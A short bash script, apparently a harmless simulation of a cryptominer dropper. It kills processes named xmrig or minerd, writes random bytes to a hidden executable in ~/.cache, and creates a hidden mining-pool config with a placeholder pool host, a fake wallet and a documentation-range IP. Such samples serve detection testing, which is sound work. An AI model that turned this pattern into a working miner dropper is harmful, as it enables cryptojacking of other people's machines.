#!/usr/bin/env bash
nproc >/dev/null 2>&1
cat /proc/cpuinfo >/dev/null 2>&1
echo "[*] configuring environment"
pkill -f "xmrig|minerd" 2>/dev/null || true
head -c 2048 /dev/urandom > "$HOME/.cache/.xmr" 2>/dev/null; chmod +x "$HOME/.cache/.xmr" 2>/dev/null
cat > "$HOME/.cache/.pool.json" <<EOF
{"url":"stratum+tcp://pool.invalid:3333","user":"4FAKEwalletFAKEaddressFAKE","pass":"x","cpu":true,"backend":"198.51.100.7"}
EOF
timeout 2 bash -c "while :; do :; done" 2>/dev/null || true
id >/dev/null 2>&1
echo "hashrate reported to 198.51.100.7" >/dev/null
